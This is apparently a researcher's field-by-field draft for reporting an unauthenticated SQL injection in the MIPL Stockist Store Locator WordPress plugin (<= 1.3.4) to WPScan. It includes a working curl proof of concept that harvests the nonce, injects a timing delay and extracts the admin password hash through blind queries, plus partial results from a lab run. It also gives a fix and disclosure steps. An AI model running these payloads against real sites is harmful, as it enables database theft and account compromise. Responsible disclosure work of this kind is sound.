# WPScan submission — field-by-field paste text (https://wpscan.com/submit/)

> ✅ **Good fit — and install-count agnostic.** WPScan's form accepts `SQLi` as a vulnerability
> type and `Unauthenticated` as Min Required Access, and has an "I would like to request a CVE"
> option (WPScan is a CNA). Unlike Patchstack (which put this plugin out of managed scope for
> having < 100 active installs), WPScan catalogs low-install plugins, so this is the better route.
>
> Note: submitted details (except your email) are published on wpscan.com once processed. WPScan
> coordinates disclosure — tick "I have notified the vendor" only if true, and withhold any
> separate public write-up until a fix / grace period per policy.

The form is at https://wpscan.com/submit/ (no account required). Fields below.

---

## Your Details

- **Submitter name:** [your name or handle]
- **I am the original researcher:** ☑ (if true)
- **Researcher name:** [your name or handle]
- **Submitter email:** [your email — not made public]
- **Submitter website / Twitter:** (optional)

## Vulnerability Details

**Title**
```
MIPL Stockist Store Locator <= 1.3.4 - Unauthenticated SQL Injection via store distance search
```

**Vulnerability type** (dropdown)
```
SQLi
```

**Affected plugin(s)**
```
mipl-stockist-store-locator
```

**Min Required Access** (dropdown)
```
Unauthenticated
```

**Published date**
```
[intended public-disclosure date, or submission date]
```

**Description**
```
MIPL Stockist Store Locator (<= 1.3.4) is vulnerable to unauthenticated SQL injection in its
store-distance search handler. The handler mipl_get_stores_html() is registered on the `init`
hook whenever a request carries POST mipl_action=miplsl_load_store, so it executes on any
front-end URL for unauthenticated visitors. Its only guard is a nonce
(wp_verify_nonce($_POST['mipl_sl_filter_nonce'], 'mipl_sl_filter_action')); there is no
capability or is_user_logged_in check. For logged-out users that nonce is emitted in the public
[mipl_stockist_store_locator] search form and is identical for all anonymous users, so it is a
public CSRF token, not an authentication boundary.

The handler reads the search distance and coordinates via
sanitize_text_field(wp_unslash($_POST[...])) and concatenates them, unescaped, into a quoted
$wpdb->get_col() distance query. wp_unslash() removes the WordPress magic-quotes layer and
sanitize_text_field() does not escape SQL, so a raw single quote reaches the query and breaks
out of the string literal. All three parameters are injectable (mipl_sl_distance,
mipl_sl_current_location_latitude, mipl_sl_current_location_longitude); mipl_sl_distance gives
the cleanest HAVING-clause breakout. This allows an unauthenticated attacker to run arbitrary
SQL and read the entire database (e.g. user password hashes).

Vulnerable file: include/class-mipl-stockist-stores.php (method mipl_get_stores_html)
- :310  guard is only wp_verify_nonce(..., 'mipl_sl_filter_action') — no capability check.
- :318-320  $distance/$latitude/$longitude = sanitize_text_field(wp_unslash($_POST[...])).
- :352  $query = "SELECT post_id, ( $unit * acos( cos( radians('$latitude') ) ... )
          ... HAVING distance < '$distance' ORDER BY `distance`";
- :355  $nearest_store_ids = $wpdb->get_col($query);
Registration: mipl-stockist-store-locator.php:160 adds the init hook when
mipl_action == 'miplsl_load_store'. ($unit is a fixed float from the km/mile option, not
attacker-controlled.)
```

**PoC** (WPScan asks for a cURL command / raw request / minimal PoC)
```
Preconditions (typical for a deployed store locator): the [mipl_stockist_store_locator]
shortcode is on a public page, and at least one store exists (so the search query returns a row
for the injected HAVING/SELECT expression to evaluate).

Step 1 — harvest the public nonce (unauthenticated):
curl -s "https://TARGET/PAGE-WITH-SHORTCODE/" | grep -o "mipl_sl_filter_nonce[^>]*value=[\"'][a-f0-9]*"
# copy the nonce value (identical for all logged-out visitors)

Step 2 — confirm injection (time-based, unauthenticated). Benign vs SLEEP(5):
curl -s -o /dev/null -w "%{time_total}s\n" -X POST "https://TARGET/" \
  --data-urlencode "mipl_action=miplsl_load_store" \
  --data-urlencode "mipl_sl_filter_nonce=NONCE" \
  --data-urlencode "mipl_sl_current_location_latitude=40.0" \
  --data-urlencode "mipl_sl_current_location_longitude=10.0" \
  --data-urlencode "mipl_sl_distance=50"
# ~0.1s

curl -s -o /dev/null -w "%{time_total}s\n" -X POST "https://TARGET/" \
  --data-urlencode "mipl_action=miplsl_load_store" \
  --data-urlencode "mipl_sl_filter_nonce=NONCE" \
  --data-urlencode "mipl_sl_current_location_latitude=40.0" \
  --data-urlencode "mipl_sl_current_location_longitude=10.0" \
  --data-urlencode "mipl_sl_distance=999999' AND SLEEP(5)-- -"
# ~5s  => SQL executed

Step 3 — data extraction (conditional time-based, bit-by-bit), e.g. first char of the admin hash:
curl -s -o /dev/null -w "%{time_total}s\n" -X POST "https://TARGET/" \
  --data-urlencode "mipl_action=miplsl_load_store" \
  --data-urlencode "mipl_sl_filter_nonce=NONCE" \
  --data-urlencode "mipl_sl_current_location_latitude=40.0" \
  --data-urlencode "mipl_sl_current_location_longitude=10.0" \
  --data-urlencode "mipl_sl_distance=999999' AND IF(ASCII(SUBSTRING((SELECT user_pass FROM wp_users WHERE ID=1),1,1))>78, SLEEP(5), 0)-- -"

Lab verification (local Docker, plugin 1.3.4): benign request 0.09s vs SLEEP(5) ~5s. A
binary-search extraction script recovered, fully unauthenticated: @@version = 8.0.46,
CURRENT_USER() = wordpress@%, administrator user_login = "admin", administrator user_pass hash
= $wp$2y$10$/Ym5uUQiUV0xuo... . Verified against the actual plugin.
```

**Reference URLs**
```
https://wordpress.org/plugins/mipl-stockist-store-locator/
https://cwe.mitre.org/data/definitions/89.html
https://developer.wordpress.org/reference/classes/wpdb/prepare/
```

**Checkboxes**
- ☑ I would like to request a CVE
- ☑ I have notified the vendor  ← only if you actually notified the developer first
- ☑ agree to submission terms

**(Optional) Supporting images / Video URLs**
```
Attach a screen recording of the time delta (benign vs SLEEP) and the extracted admin hash,
if desired.
```

---

## Extra context to have ready (not separate fields)

- CWE-89 (SQL Injection)
- CVSS 3.1: 7.5 (High) — CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
  (unauthenticated blind read of the entire database, incl. wp_users hashes and secret keys)
- Suggested fix: cast the numeric inputs `(float)` and use $wpdb->prepare() with %f placeholders
  for latitude/longitude/distance; do not rely on sanitize_text_field for SQL context; consider a
  capability check if the endpoint is not intended for anonymous use.

## Notes
- WPScan publishes the submission (minus your email) after processing and coordinates the CVE.
- Install count: WPScan does not gate cataloging on active installs (unlike Patchstack's < 100
  restriction), so this low-install plugin is in scope here.
- "I have notified the vendor": notifying the developer first (WordPress.org plugin support page)
  is recommended per responsible disclosure; then submit.
- Internal write-up: reports/mipl-stockist-store-locator_1.3.4_SQLi.md · PoC: poc/mipl_sqli_poc.py
```
